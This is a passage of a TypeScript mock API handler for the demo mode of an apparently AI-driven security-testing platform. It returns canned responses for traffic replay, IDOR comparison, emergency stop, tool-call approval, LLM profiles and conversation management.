          count: 2,
        },
      ],
    };
  }
  if (path === "/traffic/replay" && method === "POST") {
    return {
      status: 200,
      status_text: "200 OK",
      headers: { "Content-Type": ["application/json"], "X-Replay-Scope": ["admitted"] },
      body: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"100 Example Way, Suite 400"}',
      body_truncated: false,
      duration_ms: 42,
      bytes: 85,
      exchange_id: "x-9",
    };
  }
  if (path === "/traffic/diff-identity" && method === "POST") {
    return {
      exchange_id_a: String(body.exchange_id_a ?? "x-8"),
      exchange_id_b: String(body.exchange_id_b ?? "x-9"),
      status_a: 200,
      status_b: 200,
      length_a: 640,
      length_b: 655,
      similarity: 0.91,
      likely_idor: true,
      summary: "Both identities received HTTP 200 with high structural similarity (0.91) and cross-user PII fields.",
      added_keys: ["address", "phone"],
      changed_keys: ["order_id", "user_id", "amount"],
      removed_keys: [],
    };
  }
  if (path === "/traffic") return D.traffic;
  if (path === "/traffic/exchange") return D.trafficDetail;
  if (path === "/system/emergency-stop" && method === "GET") return { ...mockEmergencyStop };
  if (path === "/system/emergency-stop" && method === "POST") {
    mockEmergencyStop = {
      active: true,
      reason: String(body.reason ?? "Operator triggered emergency stop"),
      updated_by: "KUDETA",
      updated_at: new Date().toISOString(),
    };
    return { ...mockEmergencyStop, paused_tasks: 2, cancelled_chats: 1 };
  }
  if (path === "/system/emergency-resume" && method === "POST") {
    mockEmergencyStop = { active: false, reason: "", updated_by: "KUDETA", updated_at: new Date().toISOString() };
    return { ...mockEmergencyStop };
  }
  if (path === "/system/audit-events" && method === "GET") {
    return {
      events: [
        {
          id: 104,
          actor: "KUDETA",
          action: "task.scope_saved",
          target: "t-acme-web",
          detail: "Authorized scope locked to *.acme.example and 10.10.10.0/24",
          created_at: D.T("2026-07-26T03:45:00Z"),
        },
        {
          id: 103,
          actor: "KUDETA",
          action: "finding.retest_completed",
          target: "f-12",
          detail: "Verdict reproduced (proof_bound); fresh SHA-256 traffic snapshot bound",
          created_at: D.T("2026-07-26T02:11:32Z"),
        },
        {
          id: 102,
          actor: "KUDETA",
          action: "llm.profile_saved",
          target: "Anthropic Claude",
          detail: "Updated max_concurrency=6 and OAuth PKCE pool affinity",
          created_at: D.T("2026-07-26T01:30:00Z"),
        },
      ],
    };
  }
  if (path === "/system/config-snapshot" && method === "GET") {
    return { exported_at: new Date().toISOString(), settings: D.settings, agents: D.agents.length };
  }
  if (path === "/llm/discover-local" && method === "GET") {
    return {
      providers: [
        {
          id: "ollama",
          name: "Ollama",
          format: "ollama",
          base_url: "http://127.0.0.1:11434/v1",
          reachable: true,
          models: ["qwen3:32b", "deepseek-r1:32b"],
        },
      ],
    };
  }
  if (path === "/settings" && method === "GET") return D.settings;
  if (path === "/settings" && method === "PUT") return { ...D.settings, ...body };
  if (path === "/settings/web-search/test") return { ok: true, count: 5, backend: D.settings.web_search_backend };
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  if (path === "/chat")
    return {
      reply:
        "(demo) I have injected this suggestion as a high-priority intent; the work agent will execute it as soon as possible.",
      mode: "hint",
    };
  if (path === "/gc") return { removed: 0 };

  if (path === "/commands" && method === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && method === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const command of D.commandRecords) {
      const tool = command.tool || "-";
      const stat = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      stat.total++;
      if (command.is_error) stat.errors++;
      tally.set(tool, stat);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  if (path === "/llm/records" && method === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && method === "DELETE") return { deleted: 0 };
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      if (record.task_id) counts.set(record.task_id, (counts.get(record.task_id) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([taskId, count]) => ({ task_id: taskId, count })) };
  }
  if (segments[0] === "llm" && segments[1] === "records" && segments.length === 3 && method === "GET") {
    return D.llmRecordDetail(Number(segments[2]), mockLLMRecords);
  }
  if (path === "/llm" && method === "GET") return D.llmConfig;
  if (path === "/llm" && method === "POST") return { ok: true };
  if (path === "/llm/test")
    return { ok: true, latency_ms: 128, model: String(body.model ?? "claude-opus-4-8"), reply: "OK" };
  if (path === "/llm/profiles" && method === "GET") return { profiles: D.llmProfiles };
  if (path === "/llm/profiles" && method === "POST") return { id: Number(body.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (path === "/llm/pool" && method === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return {
      ...D.llmPool,
      chain: D.llmPool.chain.map((member) => ({ ...member, state: "ok", fails: 0, cooldown_secs: 0 })),
    };
  if (segments[0] === "llm" && segments[1] === "profiles" && segments.length === 3 && method === "DELETE") {
    return { deleted: Number(segments[2]) };
  }

  if (path === "/agents" && method === "GET") return { agents: D.agents };
  if (path === "/agents" && method === "POST")
    return {
      id: "9",
      key: String(body.key ?? "custom"),
      name: String(body.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (segments[0] === "agents" && segments.length === 2 && method === "GET") return D.agentDetail(segments[1]);
  if (segments[0] === "agents" && segments[2] === "triggers" && method === "GET") return { triggers: [] };
  if (segments[0] === "agents" && segments[2] === "prompts") return { versions: D.agentDetail(segments[1]).versions };
  if (segments[0] === "agents" && segments[2] === "variables")
    return { variables: D.agentDetail(segments[1]).variables };
  if (segments[0] === "agents" && segments[2] === "prompt" && segments[3] === "preview") {
    return { rendered: String(body.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  }
  if (segments[0] === "agents" && segments[2] === "visibility" && method === "GET") {
    return D.agentDetail(segments[1]).visibility;
  }

  if (path === "/conversations" && method === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && method === "POST") {
    const now = new Date().toISOString();
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(body.agent_key ?? "mainagent"),
      title: String(body.title ?? "").trim() || "New conversation",
      llm_profile_id: typeof body.llm_profile_id === "number" ? body.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (segments[0] === "conversations" && segments.length === 2 && method === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(segments[1]));
    if (!conversation) return {};
    if (typeof body.title === "string") conversation.title = body.title.trim();
    if (typeof body.pinned === "boolean") {
      conversation.pinned = body.pinned;
      conversation.pinned_at = body.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (segments[0] === "conversations" && segments.length === 2 && method === "DELETE") {
    const id = Number(segments[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && method === "POST") {
    const ids = Array.isArray(body.ids)
      ? [...new Set(body.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (segments[0] === "conversations" && segments[2] === "messages" && segments.length === 3 && method === "GET") {
    const items = mockRetestMessages[Number(segments[1])] ?? D.conversationMessages[Number(segments[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(segments[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (segments[0] === "conversations" && segments[2] === "messages" && segments.length === 4) {
    const messages = mockRetestMessages[Number(segments[1])] ?? D.conversationMessages[Number(segments[1])] ?? [];
    const item = messages.find((candidate) => candidate.seq === Number(segments[3]));
    return { detail: item?.detail ?? item?.summary ?? "" };
  }
  if (segments[0] === "conversations" && segments[2] === "messages" && method === "POST") return { status: "ok" };
  if (segments[0] === "conversations" && segments[2] === "stop") {
    stopMockRetest(Number(segments[1]));
    return { status: "stopped" };
  }

  if (path === "/tools" && method === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && method === "POST") return { key: String(body.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "(demo) Sample tool execution output.", is_error: false };

  if (path === "/mcp" && method === "GET") return { servers: D.mcpServers };
  if (path === "/mcp" && method === "POST") return { id: 3 };
  if (segments[0] === "mcp" && segments[2] === "tools") return { tools: D.mcpToolsById[Number(segments[1])] ?? [] };
  if (segments[0] === "mcp" && segments[2] === "refresh") return { tools: D.mcpToolsById[Number(segments[1])] ?? [] };
  if (segments[0] === "mcp" && segments.length === 2 && method === "DELETE") return { deleted: Number(segments[1]) };

  if (path === "/sync/scopesentry/status") {
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  }
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  if (path === "/skills" && method === "GET") return { skills: D.skills };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (segments[0] === "skills" && segments[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && method === "POST") return { name: String(body.name ?? "new-skill") };
  if (segments[0] === "skills" && segments[2] === "files" && segments.length === 3) return { files: ["SKILL.md"] };
  if (segments[0] === "skills" && segments[2] === "files" && segments.length >= 4) {
    return {
      content: "# SKILL.md\n\n(demo) This is a sample description file for this skill.",
      file: segments.slice(3).join("/"),
    };
  }

  if (segments[0] === "visibility" && method === "GET") return { agents: [] };

  if (path === "/intercept/rules" && method === "GET") return { rules: D.interceptRules };
  if (segments[0] === "intercept" && segments[1] === "rules" && segments[3] === "toggle") {
    return { ok: true, enabled: body.enabled ?? true };
  }
  if (path === "/intercept/pending" && method === "GET") {
    return { pending: mockInterceptHistory.filter((row) => row.status === "pending") };
  }
  if (segments[0] === "intercept" && segments[1] === "pending" && segments[3] === "decide") {
    const id = Number(segments[2]);
    const row =
      mockInterceptHistory.find((item) => item.id === id) ?? mockInterceptPending.find((item) => item.id === id);
    if (row?.status !== "pending") throw new Error("approval already processed or not found; refresh the records");
    if (body.decision !== "allowed" && body.decision !== "denied") throw new Error("invalid approval action");
    row.status = body.decision;
    row.decided_at = new Date().toISOString();
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = body.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = body.decision === "allowed" ? "Manually allowed" : "Manually denied";
      detail.execution_status = body.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = body.decision === "allowed" ? "Demo mode did not execute the tool." : "";
    }
    return { ok: true };
  }
  if (segments[0] === "intercept" && segments[1] === "history" && segments.length === 3) {
    const row = mockInterceptHistory.find((item) => item.id === Number(segments[2]));
    if (!row) throw new Error("approval record not found");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (segments[0] === "intercept" && segments[1] === "pending" && segments.length === 3 && method === "GET") {
    return mockInterceptPending.find((item) => item.id === Number(segments[2])) ?? null;
  }
  if (path === "/intercept/history" || (segments[0] === "intercept" && segments[1] === "task")) {
    const status = query.get("status") || "";
    const decisionSource = query.get("decision_source") || "";
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status))
      throw new Error("invalid approval status");
    if (decisionSource && !["model", "rule", "unknown"].includes(decisionSource))
      throw new Error("invalid decision source");
    const filtered = mockInterceptHistory.filter((row) => {
      let source = row.decision_source;
      if (!source) {
        if (row.rule_id) source = "rule";
        else if (row.reason?.startsWith("[model]")) source = "model";
        else source = "unknown";
      }
      return (
        (segments[1] !== "task" || row.task_id === decodeURIComponent(segments[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource)
      );
    });
    if (!query.has("page") && !query.has("size") && !status && !decisionSource) {
      return { items: filtered, total: filtered.length };
    }
    const page = Math.max(1, Number(query.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(query.get("size")) || 20));
    const offset = (page - 1) * size;
    return { items: filtered.slice(offset, offset + size), total: filtered.length, page, page_size: size };
  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && method === "GET") {
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  }
  if (path === "/intercept/judge" && method === "PUT") return { ok: true };
  if (path === "/intercept/judge/usage" && method === "GET") {
    return { calls: 0, input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0, daily: [] };
  }

  if (segments[0] === "tasks" && segments[2] === "budget") {
    const expId = Number(segments[1]) || 1;
    if (method === "GET" || method === "PUT") {
      return {
        exploration_id: expId,
        input_tokens: 48200,
        output_tokens: 9600,
        cache_read_tokens: 34100,
        cache_write_tokens: 4200,
        total_tokens: 57800,
        spend_usd: 0.142,
        cache_hit_rate: 0.71,
        max_cost_usd: 5,
        max_total_tokens: 0,
        cost_exceeded: false,
        tokens_exceeded: false,
        exceeded: false,
        profile_name: "Default",
      };
    }
  }
  if (segments[0] === "tasks" && segments[2] === "artifacts" && segments[3] && method === "GET") {
    const name = decodeURIComponent(segments[3]);
    return {
      name,
      path: `.kudeta-artifacts/${name}`,
      size_bytes: 128,
      sha256: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
      offset: 0,
      next_offset: 128,
      has_more: false,
      content: "Demo spilled artifact slice preview.\n",
    };
  }
  if (segments[0] === "llm" && segments[1] === "oauth" && segments[3] === "accounts" && method === "GET") {
    const profileId = segments[2];
    if (profileId === "1") {
      return {
        profile_id: profileId,
        accounts: [
          {
            id: "oa-1",
            provider_id: "anthropic",
            auth_mode: "oauth_pkce",
            email: "operator@acme.example",
            is_primary: true,
            active: true,
            on_cooldown: false,
            refreshable: true,
          },
          {
            id: "oa-2",
            provider_id: "anthropic",
            auth_mode: "oauth_pkce",
            email: "secondary@acme.example",
            is_primary: false,
            active: true,
            on_cooldown: false,
            refreshable: true,
          },
        ],
      };
    }
    if (profileId === "2") {
      return {
        profile_id: profileId,
        accounts: [
          {
            id: "oa-3",
            provider_id: "openai-codex",
            auth_mode: "oauth_pkce",
            email: "backup@acme.example",
            is_primary: true,
            active: true,
            on_cooldown: false,
            refreshable: true,
          },
        ],
      };
    }
    return { profile_id: profileId, accounts: [] };
  }

  if (segments.at(-1) === "side-questions") {
    if (method === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (method === "POST") throw new Error("demo mode does not support side questions");
  }

  if (["POST", "PUT", "PATCH", "DELETE"].includes(method)) return { ok: true };
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}
